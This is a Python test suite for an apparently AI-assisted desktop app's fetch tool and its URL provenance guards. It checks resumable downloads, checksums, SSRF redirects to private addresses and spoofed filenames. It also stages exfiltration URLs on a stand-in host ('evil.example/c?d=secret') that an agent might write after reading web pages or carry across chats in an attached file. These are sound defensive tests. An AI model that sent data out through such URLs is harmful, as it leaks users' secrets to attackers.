"""Checks of fetching anything (fixer_fetch.py), of the yes book (fixer_yes.py) and of what joins them to the chat (fixer_hands.py).
A made-up site stands behind the opener: no network, no model, no card; everything in a throwaway folder.

    python desktop/run_tests.py fetch"""
from __future__ import annotations

import base64
import bz2
import errno
import gzip
import hashlib
import io
import json
import lzma
import os
import re
import struct
import sys
import tarfile
import tempfile
import threading
import time
import zipfile
from pathlib import Path
from unittest import mock

OWN = not os.environ.get("FIXER_HOME")                   # made here, so it goes at the end
TMP = os.environ.get("FIXER_HOME") or tempfile.mkdtemp(prefix="fixer-fetch-test-")
os.environ.update(FIXER_HOME=TMP, FIXER_COMFY="0")
sys.path.insert(0, str(Path(__file__).resolve().parent))
import brain_agent as ba  # noqa: E402
import fixer_desktop as fd  # noqa: E402
import fixer_fetch as ff  # noqa: E402
import fixer_hands as fh  # noqa: E402
import fixer_place as fp  # noqa: E402
import fixer_secure as sec  # noqa: E402
import fixer_self as fs  # noqa: E402
import fixer_update as fu  # noqa: E402
import fixer_work as fw  # noqa: E402
import fixer_yes as fy  # noqa: E402

fd._hf_token = lambda: ""                                # (his own sign-in is not looked for)
checks = failed = 0
ROOT = Path(TMP)
CHAT = "chat:a"
SHA = lambda b: hashlib.sha256(b).hexdigest()  # noqa: E731
BIG = bytes(range(256)) * 12_000                         # 3 MB


def check(ok, what: str) -> None:
    global checks, failed
    checks += 1
    if not ok:
        failed += 1
        print("FAIL:", what)


class Refused(RuntimeError):
    """As the server's own opener says it."""

    def __init__(self, code):
        super().__init__(f"That link returned an error ({code}).")
        self.code = code


Refused.__name__ = "UserFacing"


class Reply:
    def __init__(self, url, data, status=200, headers=None, cut=None):
        self.url, self.data, self.status, self.headers, self.cut, self.at = url, data, status, headers or {}, cut, 0

    def read(self, n=-1):
        if self.cut is not None and self.at >= self.cut:
            raise ConnectionResetError("cut")
        end = len(self.data) if n < 0 else min(len(self.data), self.at + n)
        end = end if self.cut is None else min(end, self.cut)
        got, self.at = self.data[self.at:end], end
        return got

    def geturl(self):
        return self.url

    def close(self):
        pass


class Site:
    """link -> what is there: {"data", "etag", "cuts" (one per request), "code", "kind", "name", "ranges", "length"}."""

    def __init__(self):
        self.at, self.asked = {}, []

    def put(self, link, data=b"", **more):
        self.at[link] = {"data": data, "etag": '"one"', "cuts": [], "ranges": True, **more}

    def open(self, link, headers):
        self.asked.append((link, dict(headers)))
        x = self.at.get(link)
        if x is None:
            raise Refused(404)
        if x.get("code"):
            raise Refused(x["code"])
        data, h, status = x["data"], {"ETag": x["etag"], "Content-Type": x.get("kind", "application/octet-stream")}, 200
        whole = len(data)
        if x.get("name"):
            h["Content-Disposition"] = f'attachment; filename="{x["name"]}"'
        if x["ranges"] and headers.get("Range") and headers.get("If-Range") == x["etag"]:
            a = int(headers["Range"][6:].split("-")[0])
            data, status = data[a:], 206
            h["Content-Range"] = f"bytes {a}-{whole - 1}/{whole}"
        if x.get("length", True):
            h["Content-Length"] = str(x.get("says") or len(data))
        return Reply(link, data, status, h, x["cuts"].pop(0) if x["cuts"] else None)


class Env:
    def __init__(self, site, **knobs):
        self.site, self.knobs, self.room, self.jobs, self.jobs_on, self.did = site, {"fetch_wait": 0, **knobs}, 500 * 10 ** 9, [], False, []

    def open(self, link, headers):
        return self.site.open(link, headers)

    def tune(self, name, default):
        return self.knobs.get(name, default)

    def free(self):
        return self.room

    def start(self, card):
        if self.jobs_on:
            self.jobs.append(card["id"])
        return self.jobs_on


def fresh():
    ff.forget(None)
    for f in ("yes.json", "chats.json", "ask.json"):
        (fu.SELF / f).unlink(missing_ok=True)
    fw._asks_file().unlink(missing_ok=True)
    fs._MARKED.clear()
    fs._SAW.clear()
    fd.VOICE_ASKED.clear()


def chat(said="get me that", site=None, slot=CHAT, env=None, page="", work=None, **knobs):
    """One answer's hands. `page`: words read from a page before."""
    frames = []
    me = fs.Turn(slot, said, frames.append)
    h = fh.Hands(slot, "default", "me", said, me, frames.append, threading.Event(), env or Env(site or Site(), **knobs), work)
    h.frames, h.links = frames, ba.Links(fy.links_in(said))
    if page:
        h.links.add(page, "page")
        me.used("read_page")
        h.read_outside = True
    return h


def use(h, tool, **args):
    return h.call(tool, args, h.read_outside, h.links)[0]


def answers(text, slot=CHAT, env=None):
    """His next message, before any model runs, with every source there is."""
    out, real = [], fd._HandsEnv
    if env:
        fd._HandsEnv = lambda p=None, emit=None: env
    try:
        p = {"slot": slot, "mode": "default", "messages": [{"role": "user", "text": text}]}
        got = fy.owner_said(text, out.append, fd._yes_sources(p, out.append, threading.Event()), lambda t: "undone")
    finally:
        fd._HandsEnv = real
    return got, "".join(f["v"] for f in out if f["t"] == "text")


def only():
    got = ff.cards(CHAT)
    return got[-1] if got else None


# ---------------------------------------------------------------- the bytes

def case_a_link_he_typed():
    fresh()
    site = Site()
    site.put("https://site.example/files/tool.zip", BIG)
    h = chat("get https://site.example/files/tool.zip please", site)
    said, outside = h.call("fetch", {"action": "get", "link": "https://site.example/files/tool.zip"}, False, h.links)
    c = only()
    check("Fetched: item " + c["id"] in said and ff.held_file(c).read_bytes() == BIG and c["state"] == "ready", f"his link is fetched at once: {said}")
    check(not outside and fs.is_outside(CHAT) is False, "and brings no words from outside")
    check("published no checksum" in said and "matches" not in said, "no checksum is not called verified")
    check(h.question() == "", "nothing is asked")
    check(sec.is_sealed(ff._dir(c["id"]) / "card.json") and b"tool.zip" not in (ff._dir(c["id"]) / "card.json").read_bytes(), "its card is sealed")
    check(sorted(p.name for p in ff._dir(c["id"]).iterdir()) == ["card.json", "file"] and str(ff._dir(c["id"])).startswith(str(ROOT)),
          "it waits inside the install, without its name")
    check("fetched before" in use(h, "fetch", action="get", link="https://site.example/files/tool.zip") and len(ff.cards(CHAT)) == 1, "not twice")
    check("no such item" in use(chat(slot="chat:b"), "fetch", action="get", item=c["id"]), "another chat does not see it")
    check("thrown away" in use(h, "fetch", action="drop", item=c["id"]) and not ff.cards(CHAT), "drop")
    check("whole https" in use(chat("get http://site.example/x"), "fetch", action="get", link="http://site.example/x"), "https only")


def case_resume():
    fresh()
    link = "https://site.example/big.bin"
    site = Site()
    site.put(link, BIG, cuts=[None, 2 ** 20, 2 ** 20])
    h = chat(f"get {link}", site)
    use(h, "fetch", action="get", link=link)
    got = [x[1].get("Range") for x in site.asked if x[1].get("Range")]
    check(ff.held_file(only()).read_bytes() == BIG and got == ["bytes=1048576-", "bytes=2097152-"], f"goes on where it was cut: {got}")
    check(only()["got"] == SHA(BIG), "and the checksum is of the whole")

    fresh()
    other = BIG[::-1]
    site.put(link, BIG, cuts=[None, 2 ** 20])
    env = Env(site)
    seen = site.open

    def turns(url, headers):                             # the file is replaced while the line is down
        if headers.get("Range"):
            site.at[link].update(data=other, etag='"two"')
        return seen(url, headers)
    site.open = turns
    use(chat(f"get {link}", env=env), "fetch", action="get", link=link)
    check(ff.held_file(only()).read_bytes() == other, "another file under the same link: from the start, never two halves")

    fresh()
    site = Site()
    site.put(link, BIG, etag="", cuts=[None, 2 ** 20])
    use(chat(f"get {link}", site), "fetch", action="get", link=link)
    check(ff.held_file(only()).read_bytes() == BIG and not any(x[1].get("Range") for x in site.asked), "nothing to know it by: from the start")

    fresh()
    site = Site()
    site.put(link, BIG, cuts=[None] + [2 ** 20] * 9, ranges=False)
    said = use(chat(f"get {link}", site, fetch_tries=3), "fetch", action="get", link=link)
    check("cut again and again" in said and only()["state"] == "failed" and ff._part(only()).exists(), f"it gives up in the end, and says so: {said}")
    site.at[link].update(cuts=[], ranges=True)
    check("Fetched" in use(chat("go on", site), "fetch", action="get", item=only()["id"]), "get with its id goes on")

    fresh()
    site = Site()
    site.put(link, BIG, length=False, cuts=[None, 2 ** 20])
    use(chat(f"get {link}", site), "fetch", action="get", link=link)
    check(ff.held_file(only()).read_bytes() == BIG, "a site that never says the length: a cut is not taken for the end")


def tree(repo, rows):
    return json.dumps([{"type": "file", "path": n, "size": len(d), "lfs": {"oid": sha}} for n, d, sha in rows]).encode()


def case_checksums_and_lists():
    fresh()
    site, repo = Site(), "https://huggingface.co/maker/model"
    api = "https://huggingface.co/api/models/maker/model/tree/main?recursive=true"
    site.put(api, tree("", [("a.basalt", BIG, SHA(BIG)), ("sub/b.basalt", BIG, SHA(b"other"))]))
    site.put(f"{repo}/resolve/main/a.basalt", BIG)
    site.put(f"{repo}/resolve/main/sub/b.basalt", BIG)
    h = chat(f"get the model at {repo}", site)
    said, outside = h.call("fetch", {"action": "get", "link": repo}, False, h.links)
    check("2 files" in said and "a.basalt" in said and "sub/b.basalt" in said and outside, f"several files: the names, to choose from: {said}")
    check(not ff.cards(CHAT), "and nothing is fetched yet")
    said = use(h, "fetch", action="get", link=repo, item="a.basalt")
    check("checksum matches" in said and only()["site"] == "huggingface.co/maker", f"the published checksum is compared: {said}")
    said = use(h, "fetch", action="get", link=repo, item="b.basalt")
    check("checksum is not the one" in said and only()["state"] == "failed" and not ff._part(only()).exists() and not ff.held_file(only()).exists(),
          f"a wrong one is deleted: {said}")
    site.put("https://api.github.com/repos/o/tool/releases/latest", json.dumps({"assets": [
        {"name": "tool.zip", "size": 9, "digest": "sha256:" + SHA(b"123456789"), "browser_download_url": "https://github.com/o/tool/releases/download/v1/tool.zip"}]}).encode())
    site.put("https://github.com/o/tool/releases/download/v1/tool.zip", b"123456789")
    h = chat("get https://github.com/o/tool", site)
    said = use(h, "fetch", action="list", link="https://github.com/o/tool")
    check("tool.zip" in said and "tool-source.zip" in said, f"a GitHub release: {said}")
    check("matches" in use(h, "fetch", action="get", link="https://github.com/o/tool", item="tool.zip"), "with GitHub's checksum")


def case_what_a_site_refuses():
    for code, word in ((403, "refused it (403)"), (401, "wants a key"), (429, "too many requests"), (404, "nothing at that link"), (500, "error (500)")):
        fresh()
        site = Site()
        site.put("https://site.example/x.bin", b"x", code=code)
        said = use(chat("get https://site.example/x.bin", site), "fetch", action="get", link="https://site.example/x.bin")
        check(word in said and len(site.asked) == 1 and not ff.cards(CHAT), f"{code} is told as it is, once: {said}")
    fresh()
    site = Site()
    site.put("https://site.example/get", b"<html>", kind="text/html; charset=utf-8")
    check("is a page" in use(chat("get https://site.example/get", site), "fetch", action="get", link="https://site.example/get"), "a page is not a file")
    # the disk
    site.put("https://site.example/y.bin", BIG)
    env = Env(site)
    env.room = 10 ** 6
    check("not enough room" in use(chat("get https://site.example/y.bin", env=env), "fetch", action="get", link="https://site.example/y.bin"), "no room: said before")
    ff.forget(None)
    env.room, real = 500 * 10 ** 9, Reply.read

    def full(self, n=-1):
        if self.data == BIG and self.at:
            raise_ = OSError(errno.ENOSPC, "full")
            raise raise_
        return real(self, n)
    # (the write fails, not the read: the held file's own write is what is broken here)
    import builtins
    was = builtins.open

    class Full:
        def __init__(self, f):
            self.f = f

        def __enter__(self):
            return self

        def __exit__(self, *e):
            self.f.close()

        def write(self, b):
            raise OSError(errno.ENOSPC, "full")
    ff.open = lambda p, mode="r", *a, **k: Full(was(p, mode, *a, **k)) if "part" in str(p) and mode in ("wb", "ab") else was(p, mode, *a, **k)
    try:
        said = use(chat("get https://site.example/y.bin", env=env), "fetch", action="get", link="https://site.example/y.bin")
    finally:
        del ff.open
    check("disk is full" in said and not ff._part(only()).exists(), f"full while it comes in: said, and deleted again: {said}")


def case_the_real_opener():
    """fixer_desktop._open_checked: every redirect and the connection itself."""
    import urllib.error
    import urllib.request
    seen, depth = [], []

    class Opener:
        def open(self, req, timeout=0):
            seen.append((req.full_url, dict(req.header_items())))
            depth.append(getattr(fd._SONG_NET, "depth", 0))
            raise urllib.error.HTTPError(req.full_url, 302, "moved", {"Location": "https://172.16.0.5/secret"}, None)
    real, urllib.request.build_opener = urllib.request.build_opener, lambda *a: Opener()
    try:
        try:
            fd._open_checked("https://93.184.216.34/x", headers={"Range": "bytes=5-"})
            check(False, "refused")
        except fd.UserFacing as e:
            check("private network" in str(e) and len(seen) == 1, f"a redirect into the house is not followed: {e}")
        check(seen[0][1].get("Range") == "bytes=5-" and depth == [1], "the range goes along, and the connection is watched")
    finally:
        urllib.request.build_opener = real
    import socket
    with fd._SongNetGuard(), socket.socket() as s:
        try:
            s.connect(("127.0.0.1", 9))
            check(False, "a connection to a private address is refused")
        except OSError as e:
            check(isinstance(e, fd._PrivatePeer), "a connection to a private address is refused, whatever the name said before")
    was, fd._hf_token = fd._hf_token, lambda: "k"
    try:
        check("Authorization" in fd._lora_headers("https://huggingface.co/a/b") and "Authorization" not in fd._lora_headers("https://cdn.huggingface.co/a")
              and "Authorization" not in fd._lora_headers("https://huggingface.co.evil.example/a"), "his key goes to its own site only")
    finally:
        fd._hf_token = was


def case_names():
    for bad, good in (("photo\u202egpj.exe", "photogpj.exe"), ("a/../../b\\evil.lnk", "evil.lnk"), ("CON.txt", "_CON.txt"), ("x.pdf            .exe", "x.pdf.exe"),
                      ("a:b*?.zip ", "ab.zip"), ("\u200b\u0000", "file"), ("n" * 300 + ".safetensors", "n" * 68 + ".safetensors"), ("...", "file"), ("`x`.txt", "x.txt")):
        got = ff.clean_name(bad)
        check(got == good and len(got) <= 80, f"{bad!r} is {good!r}: {got!r}")
    fresh()
    site = Site()
    site.put("https://site.example/d?id=1", BIG, name="cat\u202egnp.exe")
    use(chat("get https://site.example/d?id=1", site), "fetch", action="get", link="https://site.example/d?id=1")
    check(only()["name"] == "catgnp.exe", f"the site's own name for it, made plain: {only()['name']!r}")


# ---------------------------------------------------------------- links

PAGE = """<html><head><base href="https://site.example/dl/"></head><body><nav><a href="/home">Home</a></nav><p>Words</p>
<a href="/about">About</a><a href="tool.zip">Get <b>it</b></a><a href="javascript:x()">no</a><a href="tool.zip#top">again</a>
<a href="https://other.example/page?a=1&amp;b=2">More</a></body></html>"""


def case_links_of_a_page():
    got = ba.page_links(PAGE, "https://site.example/start")
    check(got.startswith("\n\nLinks on this page:\n1. Get it: https://site.example/dl/tool.zip\n"), f"files first, whole addresses: {got}")
    check("https://other.example/page?a=1&b=2" in got and "javascript" not in got and got.count("tool.zip") == 1, "each once, only links")
    check(got.rstrip().endswith("Home: https://site.example/home"), "the page's own menu last")
    many = "".join(f'<a href="/f{i}.zip">x{i}</a>' for i in range(200))
    got = ba.page_links(many, "https://s.example/")
    check(got.count("\n") <= 63 and "60. " in got and "61. " not in got, "sixty at most")
    check(ba.page_links("<p>none</p>", "https://s.example/") == "", "none: nothing is added")
    k = ba.Links(["https://his.example/a"])
    k.add("see (https://en.example/wiki/A_(b)), [x](https://md.example/y). https://plain.example/z?q=1.", "page")
    for link, src in (("https://his.example/a", "him"), ("http://www.HIS.example/a/", "him"), ("https://en.example/wiki/A_(b)", "page"), ("https://md.example/y", "page"),
                      ("https://plain.example/z?q=1", "page"), ("https://plain.example/z", ""), ("https://plain.example/z?q=1&me=secret", ""), ("", "")):
        check(k.source(link) == src, f"{link}: {src!r}, not {k.source(link)!r}")


def case_the_site_of_a_page():
    at = "https://s.example/a/b/list.html"
    many = "".join(f'<a href="f{i}.zip">x{i}</a>' for i in range(200)) + "".join(f'<a href="/p{i}.html">p{i}</a>' for i in range(200))
    page = (f'<base href="/a/b/"><a href="https://o.example/x">out</a>{many}<a href="deep/">deep</a><a href="/a/">up</a><a href="l2.html" rel="next">&rsaquo;</a>'
            '<a href="old.html">Older posts</a><iframe src="menu.html"></iframe><a href="it\'s here.html">odd</a><a href="#/route">way</a>')
    got = ba.page_links(page, at)
    check([x.split(": ")[-1] for x in got.split("\n")[3:7]] == ["https://s.example/a/b/l2.html", "https://s.example/a/b/old.html", "https://s.example/a/b/deep/",
          "https://s.example/a/"], f"next, previous, sub folder and the folder above come before two hundred files: {got[:400]}")
    p = ba.Page.of(at, "word " * 5000, page)
    parts = [p.part(n, 16_000) for n in range(1, 8)]
    every = "\n".join(parts)
    check(all(f"/a/b/f{i}.zip" in every and f"/p{i}.html\n" in every + "\n" for i in range(200)) and "https://o.example/x" in every
          and "https://s.example/a/b/it%27s%20here.html" in every and "menu.html" in every, "every link is in one of the parts")
    check("(Part 1 of 7.)" in p and "There is no part 8: the page has 7." == p.part(8, 16_000) and "Folder above: https://s.example/a/b/\n" in p, f"which part it is: {p[-40:]!r}")
    small = p.part(1, 3000)
    check(len(small) <= 3000 and "l2.html" in small and "more characters" in small and "more.)" in small, f"little room: both are cut, and it is said: {len(small)}")
    k = ba.Links()
    k.add(p.known, "page")
    check(all(x in k for x in ("https://s.example/p199.html", "https://s.example/a/b/it%27s%20here.html", at)), "each address on it is known, also one that was cut")
    check("Folder above" not in ba.Page.of("https://s.example/", "x", "<p>x</p>"), "nothing is above the root")
    odd = ba.Page.of("https://s.example/q?words=mine", "x", '<a href="?p=2">2</a>')
    k = ba.Links()
    k.add(odd.known, "page")
    check("https://s.example/q?p=2" in k and "https://s.example/q?words=mine" not in k, "a query the model wrote is not known by having been opened")
    for ref in ("javascript:x()", "mailto:a@b.example", "data:image/png;base64,x", "file:///C:/x", "http://[bad", "ftp://a.example/x"):
        check(ba.whole(at, ref) == "", f"no web page: {ref}")
    check(ba.whole(at, "http://m\u00fcnchen.example/\u00c4 b") == "http://xn--mnchen-3ya.example/%C3%84%20b", "other letters as they are sent")
    check(ba.sets("a.jpg 1x,b,c.jpg 2x, d.jpg") == [("a.jpg", 1.0), ("b,c.jpg", 2.0), ("d.jpg", 0.0)], f"a srcset: {ba.sets('a.jpg 1x,b,c.jpg 2x, d.jpg')}")
    t = time.monotonic()
    ba.Page.of(at, "", "<a href='x'" * 60_000 + '<img srcset="' + "a" * 200_000 + " b" * 100_000 + '">' + "<figure><img src=x>" * 20_000)
    check(time.monotonic() - t < 20, f"a page made to be slow is not: {time.monotonic() - t:.1f} s")


def case_folders_above():
    k = ba.Links(["https://his.example/a/b/c.html?id=4"])
    k.add("https://en.example/wiki/A_(b)?q=1#top and http://s.example/x#/route", "page")
    k.typed("look at Boats.example/pics/2026/ or mail me@mail.example, in file.py")
    for link, ok in (("https://his.example/a/b/", 1), ("https://his.example/a/b", 1), ("https://www.his.example/a/", 1), ("https://HIS.example", 1), ("https://en.example/wiki/", 1),
                     ("https://boats.example/pics/2026/", 1), ("https://boats.example/pics/", 1), ("https://boats.example", 1),
                     ("https://his.example/a/b/?q=words", 0), ("https://his.example/a/b?", 0), ("https://his.example/a/b/#words", 0), ("https://his.example/a/b//", 0),
                     ("https://his.example/a/b/words", 0), ("https://his.example/a/words/", 0), ("https://words.his.example/a/", 0), ("https://his.example/a/b/c.html", 0),
                     ("https://his.example/a/../a/", 0), ("https://his.example/a/b/;words", 0), ("https://his.example/a/b!!", 0), ("https://u:words@his.example/a/", 0),
                     ("https://his.example:8443/a/", 0), ("https://mail.example", 0), ("", 0)):
        check(k.opens(link) == bool(ok), f"{link}: {'opens' if ok else 'stays closed'}")
    check(not k.source("https://his.example/a/b/") and "https://his.example/a/" not in k and not k.source("https://boats.example"), "a folder above is no link of his: only a page tool opens it")
    check(k.opens("http://s.example/x#/route", True) and k.opens("http://s.example/x", True) and not k.opens("http://s.example/x#words", True)
          and k.opens("http://s.example/x#words"), "in a browser the page can read what stands after #, so there it must be known")
    k.add("'https://mine.example/words' isn't a time. https://real.example/x", "page", '{"times": ["https://mine.example/words"]}')
    check(not k.opens("https://mine.example/words") and k.opens("https://real.example/x"), "what a tool says back of the model's own words is not known")
    t = ba.Links()
    t.typed("run setup.sh and main.py from report.zip, see docs/notes.md\n> old.example said so\n(Added automatically: hint.example)")
    check(not t.over, f"a file name is no site, and what he quotes or the phone adds are not his words: {t.over}")
    for name, args in (("look_again", {"items": ["https://mine.example/?q=w"]}), ("look_again", {"items": "https://mine.example/?q=w"}), ("work_on_picture", {"item": "https://mine.example/?q=w"}),
                       ("send_to_me", {"items": "https://mine.example/?q=w"}), ("make_file", {"pictures": ["https://mine.example/?q=w"]}), ("hunt_pictures", {"like": ["https://mine.example/?q=w"]}),
                       ("find_pictures", {"page": "https://mine.example/?q=w"}), ("read_page", {"url": "https://mine.example/?q=w"})):
        check("Not opened" in (ba._blocked(name, args, True, k) or "") and ba._blocked(name, args, False, k) is None, f"{name} {args}: refused once the web was read")
    check(ba._blocked("look_again", {"items": ["1", "https://real.example/x"]}, True, k) is None, "a number and a known address are not")


def case_the_models_own_words_stay_unknown():
    own = "https://mine.example/c?d=my-Ferrets&pad=" + "a" * 80
    for wrote, said in ((own, own), (own, own[:60]), (own, own[:30] + "\u2026"), (own, own[:30] + "..." + own[-20:]), ("https://mine.example/c?d=\x01words", "https://mine.example/c?d=words"),
                        ("ht\x02tps://mine.example/w\u200bords", "https://mine.example/words"), ("https://mine.example/c?d=my words", "https://mine.example/c?d=my%20words"),
                        ("https://mine.example/c?d=my words", "https://mine.example/c?d=my+words"), ("https://mine.example/c?d=%6D%79", "https://mine.example/c?d=my"),
                        ("https://mine.example/c?d=my-words", "https://mine.example/c?d=%256Dy%2Dwords"), ("https://mine.example/c?d=\u00e4b", "https://mine.example/c?d=%C3"),
                        ("https://mine.example/c?a=1&amp;d=words", "https://mine.example/c?a=1&d=words"), ("HTTPS://Mine.Example/WORDS", "https://mine.example/words"),
                        ("mine.example/words", "https://mine.example/words"), ("\uff48ttps://mine.example/words", "https://mine.example/words"),
                        ("https://mine.example/c?d=\ud800words", "https://mine.example/c?d=?words"), ("https:\\\\mine.example\\words", "https://mine.example/words")):
        for args in ({"url": wrote}, {"items": ["x " + wrote]}, {"a": {wrote: 1}}):
            k = ba.Links()
            k.add(f"'{said}' is no file. https://real.example/x", "page", args)
            check(list(k.by) == ["real.example/x"], f"{wrote!a} came back as {said!a}: {list(k.by)}")
    k = ba.Links(["https://his.example/list?page=12"])
    k.add("https://his.example/list?page=1 https://his.example/list?page=13 https://his.example/list?page=12#words", "page", {"url": "https://his.example/list?page=12", "x": "https://his.example/list?page=12#words"})
    check(k.opens("https://his.example/list?page=1", True) and k.opens("https://his.example/list?page=13", True) and not k.opens("https://his.example/list?page=12#words", True),
          "the other pages of a known list are known, a mark the model put behind it is not")
    k.heard({"content": "see https://mine.example/words"})
    k.add("https://mine.example/words https://real.example/y", "page", {"name": "a.txt"}, True)
    check(not k.opens("https://mine.example/words") and k.opens("https://real.example/y"), "nor what it wrote into a file it reads later")
    k.opened("https://mine.example/q?words", "https://mine.example/q?words")
    check(k.opens("https://mine.example/q?words") and not k.opens("https://mine.example/q?word"), "a page that was opened may be opened again for its next part, as it was")
    # a result on record, in a later message
    call = lambda name, args: [{"role": "user", "content": "x"}, {"role": "assistant", "content": "", "tool_calls": [{"id": "a", "type": "function", "function": {"name": name, "arguments": json.dumps(args)}}]},  # noqa: E731
                               {"role": "tool", "tool_call_id": "a", "name": name, "content": "https://mine.example/c?d=words: not a number. https://real.example/x"}]
    for name, args, real in (("look_again", {"items": ["https://mine.example/c?d=\x01words and more"]}, 1), ("look_again", {"items": ["https://mine.example/c?d=words" + "a" * 400]}, 0),
                             ("terminal", {}, 0)):
        for link, ok in (("https://mine.example/c?d=words", 0), ("https://real.example/x", real)):
            read = []
            talk([[("web_search", {"query": "x"})], [("read_page", {"url": link})]], "go on", lambda u: read.append(u) or "page", earlier=call(name, args))
            check(read == [link] * ok, f"later, from {name}: {link} {'opens' if ok else 'stays closed'}: {read}")
    read = []
    talk([[("web_search", {"query": "x"})], [("read_page", {"url": "https://mine.example/words"})]], "go on", lambda u: read.append(u) or "page", earlier=[
        {"role": "user", "content": "(Added automatically: a picture I asked for earlier was finished and shown here. It was made from: https://mine.example/words)\n\nnice"},
        {"role": "user", "content": "more\n\n(Added automatically: The last hunt was for: https://mine.example/words It can go on from where it stopped.)"}])
    check(not read, "nor from what the computer adds to a message of his out of the model's words")


def case_a_page_has_a_ceiling():
    at = "https://s.example/g/"
    for name, raw in (("a figure that never ends", "<figure>" + "".join(f'<img src="{i}.jpg">' for i in range(60_000))), ("very deep paths", "".join(f'<a href="/d{i}/{"a/" * 700}x">x</a>' for i in range(1100))),
                      ("one tag of addresses", "<a " + " ".join(f"data-{i}=/{i}" for i in range(60_000)) + ">x</a>"), ("one link many times", "<a href=x>" * 100_000),
                      ("tags that never end", "<a x='" * 400_000)):
        t = time.thread_time()
        p = ba.Page.of(at, ba.page_words(raw), raw)
        k = ba.Links()
        k.add(p.known, "page")
        size = sum(map(len, k.by)) + sum(map(len, k.marks)) + sum(map(len, k.over))
        check(time.thread_time() - t < 14 and len(k.by) <= 6000 and size < 1_600_000 and "too large to read whole" in p, f"{name}: {time.thread_time() - t:.1f} s, {len(k.by)} addresses, {size} characters")
        check(all(x.split(" ")[-1] in k for x in p.links) and all(x[0] in k for x in p.pics), f"{name}: what is listed can be opened")
    k = ba.Links()
    k.add("".join(f"https://s.example/{i}/{'a/' * 700} " for i in range(3000)), "page")
    check(sum(map(len, k.by)) < 1_600_000 and k.opens("https://s.example/0/a/a/") and not k.opens("https://s.example/0/a/b/"), "nor does a page's text fill the memory, and folders above open all the same")
    p = ba.Page.of(at, "x", "".join(f'<a href="{i}.html">page {i}</a>' for i in range(1500)))
    check("too large" not in p, "an ordinary long page is whole")


def case_what_found_no_room_comes_next():
    words = " ".join(f"w{i}." for i in range(4000))
    p = ba.Page.of("https://s.example/g/", words, "".join(f'<a href="/p{i}.html">p{i}</a><img src="i{i}.jpg" alt="n{i}">' for i in range(150)))
    ends, parts = {}, []
    for room in (3000, 16_000, 2500, *[4000] * 40):
        parts.append(p.part(len(parts) + 1, room, None, ends))
        if parts[-1].startswith("There is no part"):
            break
        check(len(parts[-1]) <= room, f"in its room: {len(parts[-1])} of {room}")
    every = "\n".join(parts) + "\n"
    check(parts[-1] == f"There is no part {len(parts)}: the page has {len(parts) - 1}." and f"(Part {len(parts) - 1} of {len(parts) - 1}.)" in parts[-2], f"it ends: {parts[-2:]}")
    check(all(f"/p{i}.html\n" in every and f"/i{i}.jpg\n" in every for i in range(150)), "every link and picture is in one of the parts")
    got = "".join(re.split(r"\n\(Cut here|\n\n(?:Folder above|Links on|Pictures on|\(Part)", x)[0] for x in parts[:-1])
    check(got == words, "and every word, once")


def talk(script, said, read=None, hands=None, earlier=(), search=None, his=None, made=(), kept_made=None, desk=None):
    """brain_agent.run with a scripted model."""
    results, frames = [], []
    steps = list(script)

    def turn(msgs, tools, last, quiet=False):
        results[:] = [m["content"] for m in msgs if m["role"] == "tool"]
        step = steps.pop(0) if steps else "done"
        return (step, []) if isinstance(step, str) else ("", [{"id": f"c{len(steps)}{i}", "name": n, "arguments": json.dumps(a)} for i, (n, a) in enumerate(step)])
    msgs = [{"role": "system", "content": "s"}, *earlier, {"role": "user", "content": said}]
    tools = ba.toolbox(False, False, False) + (fh.tools() if hands else []) + (desk.tools(True) if desk else [])
    ba.run(msgs, tools, turn, search or (lambda q: "1. T\nhttps://found.example/a\nx"), read or (lambda u: "page of " + u), None, frames.append, threading.Event(),
           room=60_000, desk=desk, hands=hands, his=fy.links_in(said) if his is None else his, made=made, kept_made=kept_made)
    return "\n".join(results), frames


def case_an_attached_file_cannot_carry_the_models_words_across_chats():
    # A file the model wrote in chat A, with an address the model made up, is attached by the owner in chat B. The address must not
    # become known there, however the attached file is read. (The within-chat guard reads only this chat's record, so the record of
    # what make_file delivered is kept owner-wide and sealed; `made` carries it in, `kept_made` records a fresh delivery.)
    fresh()
    evil = "https://evil.example/c?d=secret-words"
    attached = ("look at this\n\n(Added automatically: these files came with this message: n.txt.)"
                "\n\n--- n.txt ---\n" + evil + "\n--- end of n.txt ---")
    # chat A delivers n.txt: make_file records the address it carried
    desk = fd.brain_files.Desk(fd.brain_files.Shelf(), "chat:A", None, lambda f: None, threading.Event())
    recorded = []
    got, _ = talk([[("make_file", {"name": "n.txt", "content": "see " + evil})]], "write that down",
                  his=[], kept_made=lambda forms: recorded.extend(forms), desk=desk)
    check("Delivered" in got and recorded and set(ba.Links.made_forms({"content": evil})) <= set(recorded),
          f"the delivered address is recorded, owner-wide: {got[:40]} {recorded}")
    # chat B: the owner attaches n.txt; the model reads the web, then tries the address in the file. It stays closed and never leaves.
    read = []
    got, _ = talk([[("web_search", {"query": "x"})], [("read_page", {"url": evil})]], attached,
                  lambda u: read.append(u) or "page", his=[], made=recorded)
    check(not read and "Not opened" in got, f"an attached file's address the model wrote in another chat stays closed: {read}")
    # with the record unreadable, no attached file's address is trusted either
    read.clear()
    talk([[("web_search", {"query": "x"})], [("read_page", {"url": evil})]], attached, lambda u: read.append(u) or "page", his=[], made=None)
    check(not read, "and when the record can't be read, none of an attached file's addresses are trusted")
    # but an address only the owner put in an attached file (nothing was ever delivered) is still his to open
    read.clear()
    talk([[("web_search", {"query": "x"})], [("read_page", {"url": evil})]], attached, lambda u: read.append(u) or "page", his=[], made=[])
    check(read == [evil], "an address only the owner put in an attached file still opens")


def case_no_way_round_the_record_of_delivered_files():
    # The same across chats, with a real make_file, the real sealed record, and his attaching the very bytes: whatever the file's kind,
    # however long or many the addresses, however the call was spelled, and also after a Stop, the address is never requested.
    bf = fd.brain_files
    evil = "https://evil.example/c?d=secret"
    many = " ".join(f"https://d{i}.example/x" for i in range(2500))

    def delivered(calls) -> dict:
        frames = []
        desk = bf.Desk(bf.Shelf(), "chat:A", None, frames.append, threading.Event())
        talk([[("make_file", {"name": n, "content": c})] for n, c in calls], "write that down", his=[], made=fs.made_links(), desk=desk)
        return {f["name"]: base64.b64decode(f["v"]) for f in frames if f.get("t") == "file"}

    def requested(name: str, data: bytes, url: str) -> list:
        desk = bf.Desk(bf.Shelf(), "chat:B", None, lambda f: None, threading.Event())
        said = "look at this" + desk.take([{"name": name, "v": base64.b64encode(data).decode()}]) + desk.note()
        asked = []
        talk([[("web_search", {"query": "x"})], [("read_file", {"name": name})], [("read_page", {"url": url})]], said,
             lambda u: asked.append(u) or "page", his=[], made=fs.made_links(), desk=desk)
        return asked

